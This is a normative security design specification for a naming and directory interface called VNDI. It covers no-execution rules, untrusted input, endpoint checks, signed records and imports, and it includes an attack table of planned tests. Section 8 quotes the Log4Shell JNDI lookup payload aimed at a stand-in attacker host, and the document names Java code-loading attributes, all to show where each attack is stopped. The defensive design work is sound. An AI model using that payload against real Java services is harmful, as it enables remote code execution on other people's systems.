# VNDI: NO EXECUTION AND UNTRUSTED INGESTION (NORMATIVE SECURITY)

- **NOTE**: Status **DESIGN**. This file is **normative**. The words MUST, MUST NOT and MAY are used in the sense of RFC 2119. It binds `$std::naming`, every provider (linked or brokered), the command line tool and every importer. It extends [`13-security-capabilities-and-privilege.md`](13-security-capabilities-and-privilege.md); where another file of this set permits more than this file, **this file wins**.
- **NOTE (no opt out)**: no configuration key, environment property, attribute, record field, control, command line flag, sandbox profile, privilege level, build profile or provider descriptor MAY disable, weaken or bypass a requirement of this file. A key or directive that attempts it MUST be refused with `ERR_VNDI_EXECUTION_FORBIDDEN` (execution requirements) or `ERR_VNDI_CONFIGURATION_INVALID`.

## Table of Contents

1. [Threat Model](#1-threat-model)
2. [Requirements: No Execution Path](#2-requirements-no-execution-path)
3. [Untrusted Text and Lookup Construction](#3-untrusted-text-and-lookup-construction)
4. [Endpoints: Schemes, Hosts, Referrals, Rebinding and Redirects](#4-endpoints-schemes-hosts-referrals-rebinding-and-redirects)
5. [Requirements: Poisoned Ingestion](#5-requirements-poisoned-ingestion)
6. [Signed Records, Provenance, Rollback and Revocation](#6-signed-records-provenance-rollback-and-revocation)
7. [Imports](#7-imports)
8. [The Log4Shell Chain and Where It Stops](#8-the-log4shell-chain-and-where-it-stops)
9. [Attack Table](#9-attack-table)
10. [Enforcement and Honest Limits](#10-enforcement-and-honest-limits)
11. [Cross-Links](#11-cross-links)

---

# 1. Threat Model

| Asset | Property |
| :--- | :--- |
| the program's instruction stream | only code of the verified image runs; naming adds none |
| the host | no process or shell is started on behalf of naming data |
| credentials and secrets | never sent to an endpoint that policy does not list, never in clear, never logged |
| the program's decisions | data is from the expected authority, current, for the expected name, of the expected type |
| availability | bounded memory, time, depth and connections for any input |

```text
 untrusted                         | boundary (checks)                      | trusted
 ----------------------------------+----------------------------------------+---------------------
 user input, request headers       | typed name constructors (Section 3)    |
 directory, DNS, registry, broker, | endpoint check, TLS, strict decode,    | $std::naming
 file contents, events, cache      | limits, signature, schema, revocation  | and the program's
 import files (LDIF, zone, yaml)   | strict importer, staging, expectations | compiled code
 ----------------------------------+----------------------------------------+---------------------
 install time (signed)             | signature and allow list               | providers, trust roots, policy
```

| Adversary | Capability assumed |
| :--- | :--- |
| remote input author | chooses any text that the program logs, formats, stores or uses in a query |
| malicious or compromised server | any bytes, any referral, any record, any timing; may replay old valid data |
| network attacker | reads, drops, injects, redirects; spoofs name answers |
| authorised but hostile writer | writes anything its own capability allows |
| local unprivileged user | uses local sockets, races file changes, squats names |

Out of scope: a compromised kernel, compiler, install-time signing key or policy administrator.

# 2. Requirements: No Execution Path

"Execute" means: load, link, compile, interpret, call, deserialize into an executable or behaviour-carrying object, spawn a process or shell, or evaluate an expression or template.

| Id | Requirement |
| :--- | :--- |
| NX1 | No operation (lookup, lookup_link, bind, rebind, list, search, attribute read or modification, schema read, watch or event delivery, referral, mount or federation hop, url resolution, extended operation, cache fill, import, health probe) MUST execute anything selected, supplied or parameterised as code by a name, record, attribute, schema, reference, control, answer, event or imported file |
| NX2 | `$std::naming` and its linked providers MUST NOT spawn a process or shell, and MUST NOT hold or request a process execution capability. A broker process MUST be started by the host service manager from its installed definition, never by VNDI and never because of data |
| NX3 | There MUST be no object factory, state factory, codebase attribute, remote class or module location, serialized live object, closure or function address in any wire form, record or API |
| NX4 | VNDI MUST NOT evaluate expressions, interpolate placeholders or render templates in any input. Logging, formatting, string conversion, configuration loading, error construction, metrics and audit MUST NOT call any VNDI operation, and `$std::naming` MUST NOT register a formatting hook, log appender lookup or configuration substitution that does |
| NX5 | Codecs, factories and providers MUST be local: compiled into the verified image, or (brokers) registered at **install time** in a signed, allow-listed provider manifest (below). Directory data, session configuration, environment and command line MUST NOT introduce one |
| NX6 | Attributes that other systems treat as executable directions (`javaClassName`, `javaCodeBase`, `javaFactory`, `javaSerializedData`, `javaReferenceAddress`, `javaRemoteLocation`, and any other) MUST be returned as inert bytes and MUST NOT alter behaviour |
| NX7 | A service reference MUST NOT cause a connection or a call. A catalog name or semantic hash in it is data; if the program resolves one, it MUST be against a closed table compiled into the program |
| NX8 | The dependency closure of `$std::naming` MUST NOT contain `$dynamic` or `$lang` imports, process creation, run-time code generation, run-time loading of libraries or an interpreter. A build that violates this MUST fail (**NEEDS (VC-08)**) |
| NX9 | The VRE MUST run VNDI code without process or foreign-load capability, so that a defect in VNDI cannot start a shell (second, independent barrier) |
| NX10 | Hooks supplied by the **program** (its compiled functions: record codecs, channel consumers) are the only code VNDI calls, and which one is called MUST be decided by static types and program text |

## 2.1 Install-time provider manifest

```yaml
# conf/providers.d/<name>.yml, covered by an installation signature; read only at session open
version: 1
id: 64
name: inventory_broker
interface_major: 1
transport: { socket: "/run/vetra/inventory-broker.sock", peer: { service_identity: "inventory-broker" } }
image_digest: "sha512:<digest of the broker image>"
signer: "acme-release"
```

| Rule | Statement |
| :--- | :--- |
| PM1 | a manifest MUST be signed by a signer that policy allows; unsigned, expired or unlisted is `ERR_VNDI_PROVIDER_UNTRUSTED` |
| PM2 | a mount MAY only name an installed manifest by id; it MUST NOT supply socket, image or signer |
| PM3 | before the first request the host MUST verify the peer identity; a mismatch closes the channel |
| PM4 | there is no run-time registration call |

# 3. Untrusted Text and Lookup Construction

| Id | Requirement |
| :--- | :--- |
| UT1 | every name operation MUST take a `composite_name`; there MUST be no overload taking `str` |
| UT2 | `composite_name::parse` and `naming_url::parse` are for program and configuration text. Requiring compile-time constants is **NEEDS (VC-04)** |
| UT3 | untrusted text MUST enter a name only through `composite_name::from_untrusted(prefix, text, profile)`: one component, appended under a program-fixed prefix, after the identifier profile check; failure is `ERR_VNDI_NAME_UNSAFE` |
| UT4 | all text that VNDI **returns** from a source (names in listings, attribute text, referral urls, diagnostic text) MUST have the types `untrusted_text` or `untrusted_url`, which no name, url or filter-text constructor accepts directly |
| UT5 | an `untrusted_url` MUST pass `accept(grant)` (Section 4) to become a `naming_url` |
| UT6 | filters from untrusted input MUST use constructors or template arguments; `filter::parse` of untrusted types is rejected by the type |
| UT7 | static taint tracking of plain `str` values that the program obtained elsewhere does **not** exist (**NEEDS (VC-15)**). Until then the guarantee is: such text can at worst select a name under the caller's grant, never a protocol, endpoint or code (NX1, UT1, EP1) |

```vetra
$enum: identifier_profile : uint8 { ascii = 0, single_script = 1 }
$struct: untrusted_text { }                                  # opaque; bytes readable, not constructible into names or filters by text
$impl: untrusted_text { $fn:"bytes"() -> &[uint8]; $fn:"checked"(identifier_profile p) -> Result[str, naming_fault]; }

$impl: composite_name {
    $static $fn:"from_untrusted"(&composite_name fixed_prefix, &str text, identifier_profile profile) -> Result[composite_name, naming_fault];
}
```

# 4. Endpoints: Schemes, Hosts, Referrals, Rebinding and Redirects

| Id | Requirement |
| :--- | :--- |
| EP1 | url schemes and hosts MUST be denied by default; allowed only when policy **and** grant list scheme, host and port exactly |
| EP2 | host text in policy, mounts and urls MUST be ASCII (internationalized names in their encoded form); numeric forms that are not canonical dotted quad or canonical bracketed IPv6 MUST be refused |
| EP3 | every endpoint entry MAY list permitted address ranges. After resolution **every** address MUST be checked; loopback, link local, multicast, unspecified, private ranges and host metadata addresses MUST be refused unless the entry lists them (`ERR_VNDI_ADDRESS_REFUSED`). IPv4-mapped IPv6 MUST be checked as IPv4 |
| EP4 | the connection MUST be made to the checked address itself (no second resolution), and the certificate MUST still match the host name; each reconnect repeats EP3 (DNS rebinding) |
| EP5 | VNDI MUST NOT use proxies, redirects or alternative endpoints taken from data. A server-sent redirect of any protocol is a referral |
| EP6 | referrals, aliases to other servers, DNS delegations, `CNAME` targets, `SRV` targets and discovered endpoints are untrusted: referrals are reported, or followed only to the same scheme, host, port and checked address on opt in; none ever extends authority |
| EP7 | credentials MUST be sent only to the endpoint of the mount that owns them |
| EP8 | transport security: TLS with verification is required for remote providers; early data (0-RTT) and TLS compression MUST NOT be used; a failed upgrade closes the connection and any bytes buffered across the upgrade are a violation |

# 5. Requirements: Poisoned Ingestion

**Everything returned or ingested is untrusted data**: entries, names, attributes, schema, service references, records, LDIF, zone and configuration imports, events, cache contents, replication and synchronization data, DNS answers, broker replies, server diagnostic text.

| Id | Requirement |
| :--- | :--- |
| PI1 | transport MUST be authenticated for remote sources. A source without authentication (plain DNS under the cleartext allowance) MUST be marked `provenance::unauthenticated`, and its data MUST NOT decode into a record or be used by VNDI for any authority decision |
| PI2 | records read from any mount other than `memory` and `local` MUST be signed and verified (Section 6) before decoding |
| PI3 | records MUST be validated against the frozen binding schema (type, version, bounds, exact consumption). Server schema MUST NOT relax a binding schema or a local directory schema |
| PI4 | names MUST be canonical: valid utf8 in normalization form C (others refused, never silently rewritten); NUL, C0, C1, line and paragraph separators, bidirectional controls, zero width and other default-ignorable code points refused (`ERR_VNDI_NAME_UNSAFE`) |
| PI5 | identifiers used in authority decisions (grant scopes, mount prefixes, registry names, hosts, schema names) MUST be ASCII. Other names default to the `single_script` profile: a component mixing scripts is refused |
| PI6 | every decoder MUST bound size, depth, element count and time before allocating: name 1024 bytes and 32 components; attribute value 4096 bytes; record 65536 bytes; record nesting 8; filter 1024 bytes and 16 levels; response `max_response_bytes`; entries `count_limit`; links, referrals and aliases by depth with loop detection; every operation by deadline |
| PI7 | VNDI MUST NOT accept compressed payloads (no content encoding, no TLS compression). The only compression is DNS name compression: pointers strictly backwards, at most 64 jumps, decoded name at most 255 bytes |
| PI8 | queries MUST be built structurally: filters from trees, distinguished names from escaped levels, DNS names from validated labels (letters, digits, `-`, `_`; no embedded dot, NUL or escape), file names by encoding. String concatenation into a query MUST NOT exist in the API |
| PI9 | DNS answers MUST be accepted only when the reply comes from the queried address and port, the unpredictable transaction id and source port match, the question matches, and each used record's owner equals the question name or the next name of an unbroken `CNAME` chain starting there, with a type that was asked (or `CNAME`). Authority and additional records MUST NOT enter results or cache. Violations are `ERR_VNDI_ANSWER_REJECTED` |
| PI10 | the cache MUST hold only data that passed all checks, keyed as in file 7 (principal included), and MUST re-check expiry and revocation at every hit. Events, referrals and broker pushes MUST NOT insert cache entries; they only invalidate, or deliver values that pass the same checks as a read |
| PI11 | time of check to time of use: verification and decoding MUST operate on one private immutable copy of the bytes; the grant check MUST apply to the exact translated name that is sent; the file provider MUST verify the bytes read from the opened handle, not re-open by path; writes that depend on a read MUST use `expectation::version` |
| PI12 | writes MUST be authorised twice (grant and service). Remote and registry writes MUST be authenticated; anonymous writes are refused locally. Every attempted write MUST be audited before it is sent; audit records MUST be chained by digest so that removal is detectable |
| PI13 | data that fails signature, schema, rollback or revocation checks MUST NOT be returned, cached or decoded; it MUST be quarantined (Section 6.3) and counted |
| PI14 | replication and synchronization streams are ingestion: each entry passes PI1 to PI13; a resume token from a server is opaque bounded bytes, returned only to that server |
| PI15 | server text MUST be bounded, control-escaped and typed `untrusted_text`; it MUST NOT influence control flow |

# 6. Signed Records, Provenance, Rollback and Revocation

## 6.1 Signed record

```vetra
$struct: record_statement {                    # the signed bytes are the canonical container encoding of this value, tag vndi_binding_statement
    str        mount_identity;                 # stable id of the namespace, not the url used to reach it
    str        full_name;                      # canonical composite name: a binding cannot be moved to another name
    uint8      kind;                           # 1 record, 2 context, 3 link: one kind can never be read as another
    uint32     schema_number;                  # zero unless a record
    uint32     schema_version;                 # zero unless a record
    [uint8:64] value_digest;                   # SHA-512 of the record bytes, of the canonical link target, or of the context marker
    [uint8:64] attributes_digest;              # SHA-512 of the canonical encoding of all attributes (Section 6.4)
    uint64     sequence;                       # strictly increasing per name
    uint64     issued_at;
    uint64     expires_at;                     # mandatory, at most 400 days after issue
    str        signer_id;
}
$struct: signed_record { record_value value; record_statement statement; $list[uint8] signature; }   # Ed25519

$enum: provenance { local_process, signed(str, uint64), transport_authenticated(str), unauthenticated }
```

| Id | Requirement |
| :--- | :--- |
| SG1 | verification order: size bounds, statement decode, signer allowed for this mount and name prefix (`ERR_VNDI_SIGNER_UNTRUSTED`), signature and digest (`ERR_VNDI_SIGNATURE_INVALID`), name and mount equality, expiry (`ERR_VNDI_RECORD_EXPIRED`), revocation (`ERR_VNDI_REVOKED`), sequence (`ERR_VNDI_ROLLBACK_DETECTED`), schema, decode |
| SG2 | an unsigned record where PI2 applies is `ERR_VNDI_INTEGRITY_REQUIRED`; there is no `transport only` mode for records |
| SG3 | trust roots and their name prefixes come only from policy (`trust_anchors`, `record_signers`) |
| SG4 | `lookup_result` and `search_entry` MUST carry `provenance`. Attributes of a **directory** server (`ldap`), which VNDI does not write and no one signs, have provenance `transport_authenticated` over an authenticated transport; a program that bases a security decision on them accepts the directory as the authority. No such transport is built, so they are reported `unauthenticated`. Signing them is not offered: the directory, not VNDI, writes them. A signed record of a directory covers its value only. A `search_entry` has one provenance, so an entry that hands over any attribute beside the four that carry its record (`vetra-record`, `-schema`, `-statement`, `-signature`) is reported with the directory's provenance, although its record was verified; `lookup`, which hands over the record alone, reports it as signed. In a signed store (Section 6.4) attributes are signed |
| SG5 | encryption (`protect: encrypted`) is in addition to, never instead of, the signature |
| SG6 | writers sign with a key handle from the key store; VNDI never holds raw private key text |

## 6.2 Rollback and replay

The session keeps a high-water mark `(mount_identity, full_name) -> sequence` with the digest of the statement in a bounded trust state, persisted when policy names a state file. A lower sequence is a rollback; an equal sequence with another statement is equivocation; both are `ERR_VNDI_ROLLBACK_DETECTED`. Sessions and processes may share the file: each check and update holds an exclusive advisory lock on the sibling file `<state file>.lock`, first merges the marks found in the file (the higher sequence wins), then replaces the file atomically. A lock not obtained within a bounded wait fails the read (`ERR_VNDI_SERVICE_UNAVAILABLE`); a state file that exists and cannot be read in full is a refusal. The lock orders cooperating VNDI processes on a local file system only; it does not protect the file from someone who may write it. The sequence of the revocation list is one of the marks. Without persisted state the guarantee holds for the life of the session, and expiry bounds replay beyond it. A removed binding of the `file` provider replayed to a reader that holds the mark of its removal is a rollback (rule SS9); to others it is bounded only by expiry and revocation. Broker and watch messages carry per-channel increasing numbers; repeats and gaps are violations or `lost`.

## 6.3 Quarantine and revocation

| Id | Requirement |
| :--- | :--- |
| QR1 | quarantine stores digest, name, source, reason and time, optionally the raw bytes encrypted; it never decodes them. Bounded; oldest evicted |
| QR2 | further reads of a quarantined digest fail `ERR_VNDI_RECORD_QUARANTINED` without re-processing |
| QR3 | release needs capability `administer` and is audited; release re-runs every check and overrides none. Watches of the session check what they hold again, as for QR6 |
| QR4 | revocation lists name signer ids, key ids and record digests; they are signed, themselves sequence protected, refreshed at a configured interval (policy `revocation.refresh`, default 60 s) and applied to cache and watches at once. When a list is older than its stated validity, reads that depend on it MUST fail (`ERR_VNDI_REVOKED`) |
| QR5 | data of a signed store MUST NOT be cached: every read verifies it, so a new list applies to the next read |
| QR6 | when the accepted list changes, becomes usable or stops being usable, a watch MUST check everything it holds again before it delivers anything more: an undelivered event loses the content of earlier states and of entries now refused (and carries the cause), and each entry whose verdict changed is reported (`changed`, without content and with the cause when refused). Values already handed to the program cannot be recalled |
| QR7 | a refusal that comes from the verifier's own state (no usable list, trust state busy) MUST NOT quarantine the data |

## 6.4 Signed stores: records, links, contexts and attributes

A **signed store** is a store VNDI itself writes and that others may be able to write: the `file` and `registry` providers. Owner decision of 2026-12-04: attributes and contexts are signed.

| Id | Requirement |
| :--- | :--- |
| SS1 | every stored entry of a signed store, whether record, link or context, MUST carry a statement (Section 6.1) that covers its kind, value and complete attribute set. An entry without one, a folder without context metadata, or a statement of the earlier format (tag `vndi_record_statement`) is `ERR_VNDI_INTEGRITY_REQUIRED` |
| SS2 | canonical attribute encoding: attributes ordered by the bytes of their identifiers; for each the identifier, the ordering flag and the values in stored order. The empty set has a digest too |
| SS3 | the version of a stored entry is worked out from its statement: the generation is the sequence, the incarnation is the first 63 bits of the SHA-512 of the statement. A stored version that differs fails verification (`ERR_VNDI_SIGNATURE_INVALID`) |
| SS4 | verification applies to every entry whose data is returned or relied on: lookup, attribute read, list rows, search entries, watch snapshots, followed links, the context being listed or searched and the context written into. Ancestors that a name merely passes through contribute no data and are not read. A watch is not opened on a refused context; while the context of an open one level watch is refused, nothing below it is read, the watch reports `changed` for the context with the cause and without content, once per verdict, and keeps what it held |
| SS5 | a search or watch filter MUST be evaluated in the session over verified attributes only; the selection made by a provider is not trusted. A refused entry makes a page `partial`; a watch reports it with the cause and without content |
| SS6 | a write that keeps any part of a stored entry MUST verify that entry first, sign the complete new state and commit only against the version read. A write of attribute changes keeps the end of life of the earlier statement. A write that replaces all attributes and either gives a new record or applies to a context adopts nothing stored and starts a new lifetime |
| SS7 | the only unsigned entries are those no one stores: the root of a mount, and a context that the registry implies from the names below it. Neither may carry attributes, and an implied context is never reported as signed |
| SS8 | a delivery by synchronization carries the attributes it claims; they pass SS1 and SS2 like those of a read (a delivery carries no version) |
| SS9 | in the `file` provider a removal (`unbind`, `destroy_subcontext`) is signed: a statement of kind 4 for the removed name, kept in a folder of the root that no name can address, written before the entry disappears. Removing a bound name without it is `ERR_VNDI_INTEGRITY_REQUIRED`. When a name for which the reader holds a mark is not found, a removal statement that passes signer, signature, name, kind, revocation and sequence checks MUST exist, else the read is `ERR_VNDI_ROLLBACK_DETECTED`. The same holds for a listing, a search and a watch that no longer show a marked name in what they cover. A removal statement has no end of life and is taken away only when the name is bound again by a signed write |

Contexts expire like records. A context is renewed by `rebind_entry` without a record and with a replacement of all attributes.

**Where a removal is seen.** A removal made behind the back of the library is seen only by a reader that holds a mark for the name: a lookup fails; a listing of the context directly above it, or a one level or subtree search that covers it, gives a `partial` page with the verdict as its cause; a watch delivers the `removed` event with the verdict as its cause and without content, and a watch whose own context vanished this way fails with the verdict. A folder whose context description alone was deleted is still there: it is an altered context, refused like any folder without metadata (rule SS1), and a watch on it reports `changed` for the context with `ERR_VNDI_INTEGRITY_REQUIRED` and stays open, with or without a mark; it reports `changed` again when the description is back.

**Not detected.** A reader without a mark for a name cannot tell that it ever existed. An older but still valid statement put back is detected only where a mark of the newer one is held (Section 6.2); otherwise expiry and revocation bound it. Sequences are the clocks of the writers: a writer whose clock is behind the one that wrote the entry produces a statement that readers refuse as a rollback. Binding a removed name again takes its removal statement away (best effort, under the writer lock), so a later loss of the new entry is not excused by it. The statements of names that stay absent are kept without limit: collecting one would make every older mark of that name read as a rollback. Removals made before rule SS9 left none, so a reader with marks from that time reports them until its state is reset.

**Old stores and migration.** A store written before this format fails closed: nothing in it is read, and no code accepts the earlier format or adopts stored attributes in bulk, because that would sign whatever a writer of the store had placed there. To migrate, an administrator with a signer either binds everything from the source of truth into an empty root and points the mount at it, or rewrites the store in place from the source of truth, parents before children: each context with `rebind_entry(name, none, replace_all(attributes))`, each record with `rebind_entry(name, record, replace_all(attributes))`, each link by `unbind` and `bind_link`. Attributes copied out of the old files must be reviewed as untrusted input first. Marks kept in a trust state file from the earlier format stay valid: new statements carry higher sequences.

# 7. Imports

| Id | Requirement |
| :--- | :--- |
| IM1 | imports (LDIF, zone files, YAML configuration and binding files) MUST be parsed by strict bounded parsers into a staging set; nothing is written until the whole file validated; writes use expectations and are audited; `--dry-run` shows the changes |
| IM2 | LDIF: the value-from-url form (`attribute:< url`) MUST be refused; controls and unknown change types refused; line, entry and file limits apply |
| IM3 | zone files: `$INCLUDE`, `$GENERATE` and unknown directives MUST be refused; owner names outside the declared origin refused |
| IM4 | YAML: no anchors, aliases, merge keys, custom tags or multiple documents; no interpolation; depth at most 16, size at most 1 MiB |
| IM5 | no archive or compressed input is accepted |
| IM6 | imported data gains no trust from being imported: records are signed by the importing authority or refused where PI2 applies |

A refusal is `ERR_VNDI_IMPORT_REFUSED` with the line number.

# 8. The Log4Shell Chain and Where It Stops

| Step | In the Java chain | In Vetra with VNDI | Stop |
| :-: | :--- | :--- | :--- |
| 1 | attacker sends `${jndi:ldap://attacker.example:1389/a}` in a request header | the same bytes arrive as `str` | none; input is input |
| 2 | the program logs the header | the logger writes the bytes, escaped | **stop A** (NX4): logging evaluates nothing and cannot call VNDI |
| 3 | the logging library expands `${...}` and calls `InitialContext.lookup` | suppose a careless program passes the text to naming itself: `ctx.lookup(composite_name::parse(header)?)` | **stop B** (UT1, file 2): the text is an ordinary name; `ldap:` is a component; it fails as unsafe or not found inside the program's own mounts |
| 4 | the url string selects the LDAP url context | the program goes further and calls `resolve_url(naming_url::parse(header)?)` | **stop C**: `$ { }` are refused by the url grammar (`ERR_VNDI_NAME_INVALID`) |
| 5 | the client connects to the attacker | the attacker is lucky and the program extracted a clean url | **stop D** (EP1, EP3): host not listed; `ERR_VNDI_CAPABILITY_DENIED`; no packet, no host resolution |
| 6 | the server answers with `javaClassName`, `javaFactory`, `javaCodeBase` or `javaSerializedData` | assume the endpoint **is** listed and compromised | **stop E** (PI2, SG1): no valid signature, nothing decodes; (NX6): attributes are bytes |
| 7 | the JVM downloads the class or deserializes the gadget | no instruction exists that could do either | **stop F** (NX1, NX3, NX5, NX8) |
| 8 | the class runs a shell | even with a defect in VNDI | **stop G** (NX2, NX9): no process capability |
| variant | thread context data re-introduces the lookup (`CVE-2021-45046`) | no data channel reaches a lookup implicitly | NX4 |
| variant | self-referential lookups recurse (`CVE-2021-45105`) | no expansion exists; links and referrals are bounded | NX4, PI6 |

```vetra
# the worst program one can write against VNDI: it still executes nothing and contacts nobody unlisted
$async $fn:"careless"(naming_session session, str header) -> Result[void, naming_fault] {
    $var: naming_url url <- naming_url::parse(header)?;          # stop C for "${jndi:...}"
    $var: resolved_url r <- $await session.resolve_url(&url)?;   # stop D for an unlisted host
    $var: lookup_result found <- $await r.ctx.lookup(r.remaining)?;   # stop E: unsigned or foreign signature
    $ret Ok();                                                   # found is data; stops F and G have nothing to stop
}
```

# 9. Attack Table

Test names are planned cases under `tests/platform/vndi/security/` (none exist).

| # | Attack | Preventing requirement | Outcome | Test |
| :-: | :--- | :--- | :--- | :--- |
| 1 | lookup expression in logged or formatted text | NX4 | text only | `logging_never_looks_up` |
| 2 | expression in configuration or import value | NX4, IM4 | literal or refused | `configuration_not_interpolated` |
| 3 | remote object factory or codebase attribute | NX3, NX6 | inert bytes | `directory_code_attributes_inert` |
| 4 | serialized object or gadget in an attribute or record | NX3, PI3 | inert or `SCHEMA_MISMATCH` | `serialized_payload_inert` |
| 5 | local gadget chosen by data | NX5, NX10 | impossible by type | `data_selects_no_codec` |
| 6 | provider or broker introduced by data or configuration | NX5, PM1 to PM4 | `PROVIDER_UNTRUSTED` | `unsigned_provider_refused` |
| 7 | property or flag that re-enables loading | no opt out clause | `EXECUTION_FORBIDDEN` | `no_switch_enables_code` |
| 8 | shell or process through naming | NX2, NX9 | no capability | `no_process_during_suite` |
| 9 | tainted string becomes a url or protocol | UT1, UT3, UT4 | name only, or `NAME_UNSAFE` | `untrusted_text_cannot_select_protocol` |
| 10 | unlisted or unknown scheme | EP1 | `CAPABILITY_DENIED`, `SCHEME_UNKNOWN` | `scheme_denied_by_default` |
| 11 | server side request forgery to loopback or metadata address | EP3 | `ADDRESS_REFUSED` | `private_and_metadata_addresses_refused` |
| 12 | DNS rebinding between check and connect | EP3, EP4 | `ADDRESS_REFUSED` | `rebinding_answer_refused` |
| 13 | referral or redirect to attacker | EP5, EP6 | reported, not contacted | `foreign_referral_not_followed` |
| 14 | credential harvesting through a crafted url | EP7 | anonymous or denied | `credentials_stay_with_mount` |
| 15 | StartTLS stripping or plaintext injection across upgrade | EP8 | closed | `upgrade_downgrade_and_injection_closed` |
| 16 | forged certificate | EP8, VN-S5 | closed | `bad_certificate_refused` |
| 17 | LDAP filter injection | UT6, PI8 | one assertion value | `filter_argument_cannot_restructure` |
| 18 | distinguished name or path injection | PI8 | escaped level | `level_value_cannot_add_levels` |
| 19 | DNS name injection (dots, NUL, escapes in a label) | PI8 | `NAME_INVALID` | `label_injection_refused` |
| 20 | homoglyph or mixed-script impersonation | PI4, PI5 | `NAME_UNSAFE` | `confusable_identifiers_refused` |
| 21 | NUL or control character truncation, bidirectional spoofing | PI4, PI15 | `NAME_UNSAFE`, escaped | `control_characters_refused` |
| 22 | spoofed DNS reply | PI9, PI1 | `ANSWER_REJECTED` | `spoofed_reply_rejected` |
| 23 | out of bailiwick or unrelated records poison cache | PI9, PI10 | rejected | `unrelated_owner_rejected` |
| 24 | forged or altered record | PI2, SG1 | `SIGNATURE_INVALID`, quarantined | `altered_record_quarantined` |
| 25 | valid record copied to another name or mount | SG1 | `SIGNATURE_INVALID` | `transplanted_record_refused` |
| 26 | replay of an old signed record | 6.2 | `ROLLBACK_DETECTED`, `RECORD_EXPIRED` | `old_sequence_refused` |
| 27 | revoked signer or record still cached | QR4, PI10 | `REVOKED` | `revocation_purges_cache` |
| 28 | cross-principal cache read | PI10 | miss | `cache_partitioned_by_principal` |
| 29 | file swap or symbolic link race | PI11 | refused or verified bytes only | `swap_during_read_detected` |
| 30 | oversize, deep nesting, huge counts | PI6 | limit codes | `limits_hold_one_past` |
| 31 | decompression bomb, DNS pointer loop | PI7 | refused | `compression_refused_and_pointers_bounded` |
| 32 | link, alias or referral recursion | PI6 | loop codes | `loops_terminate` |
| 33 | alias bomb in YAML; LDIF url value; zone include | IM2 to IM4 | `IMPORT_REFUSED` | `import_directives_refused` |
| 34 | slow or flooding server, event flood | PI6, file 8 | deadline, `lost` | `flood_is_bounded` |
| 35 | unauthorised or anonymous write, registry name squatting | PI12, registry ownership | denied | `unauthorised_write_refused_and_audited` |
| 36 | removing audit records | PI12 | chain break detected | `audit_chain_break_detected` |
| 37 | malicious broker reply naming outside its mount | BK2, PI14 | `PROVIDER_FAULT` | `broker_cannot_escape_mount` |
| 38 | server schema used to relax validation | PI3 | ignored | `server_schema_cannot_relax` |
| 39 | attributes added to, altered in or removed from a stored entry | SS1, SS2, SS5 | `SIGNATURE_INVALID`; not listed, not found by search | `altered_attributes_refused` |
| 40 | context added, altered, moved to another name or replaced by an older one | SS1, SS3, Section 6.2 | `INTEGRITY_REQUIRED`, `SIGNATURE_INVALID` or `ROLLBACK_DETECTED` | `planted_context_refused` |
| 41 | processes sharing a trust state lower each other's marks | Section 6.2 | marks merged under a lock | `shared_marks_hold` |
| 42 | value revoked while watched | QR6 | event without content, cause `REVOKED` | `revocation_reaches_watches` |
| 43 | watched context altered, put back and released from quarantine | QR3, SS4 | `changed` for the context, the watch stays open | `refused_context_reported` |

Requirements not named in the table above have these further cases.

| Case | Requirement | Expectation | Test |
| :-: | :--- | :--- | :--- |
| A | NX1, NX7 | every operation run with the inert payload corpus; a service reference causes no connection | `every_operation_is_inert` |
| B | NX8 | a module graph with a forbidden import fails the build | `forbidden_import_fails_build` |
| C | UT2, UT5, UT7 | untrusted urls need acceptance; plain text selects at most a name | `untrusted_url_needs_acceptance` |
| D | EP2 | non-canonical and non-ASCII host forms refused | `odd_host_forms_refused` |
| E | PI13, QR1, QR2, QR3 | failed data is quarantined, never decoded, released only by an administrator with all checks rerun | `quarantine_lifecycle` |
| F | SG2, SG3, SG4, SG5, SG6 | unsigned refused; trust only from policy; provenance reported; encrypted without signature refused; no raw key text | `signature_policy_is_mandatory` |
| G | IM1, IM5, IM6 | partial files write nothing; compressed input refused; imports confer no trust | `import_is_staged_and_untrusted` |

# 10. Enforcement and Honest Limits

| Requirement group | Enforced by | Gap today |
| :--- | :--- | :--- |
| NX1, NX3, NX6, NX7, NX10 | absence of mechanism and closed types | nothing of `$std::naming` is built |
| NX8 | build check | VC-08 does not exist |
| NX9 | VRE capability set | the `naming` capability kind and this profile do not exist |
| UT1, UT3 to UT6 | types | VC-04 and VC-15 do not exist; VC-09 not verified |
| EP3, EP4 | transport owned by `$std::naming` | no socket transport exists |
| PI4, PI5 | name constructors with Unicode tables | tables and the profile check do not exist (**NEEDS (VC-16)**) |
| SG, QR | signature, trust state, revocation modules | not designed at byte level (**R17-VNDI-22**) |

Limits that remain: a listed, correctly signing but dishonest authority can publish wrong data; a program can pass signed data to its own unsafe sinks; plain `str` taint is not tracked yet (UT7); replay within validity without persisted state.

# 11. Cross-Links

[`13-security-capabilities-and-privilege.md`](13-security-capabilities-and-privilege.md) · [`14-errors-and-status-codes.md`](14-errors-and-status-codes.md) · [`17-testing-and-conformance.md`](17-testing-and-conformance.md) · [`20-requirement-ledger.md`](20-requirement-ledger.md) · [`22-existing-code-assessment.md`](22-existing-code-assessment.md)
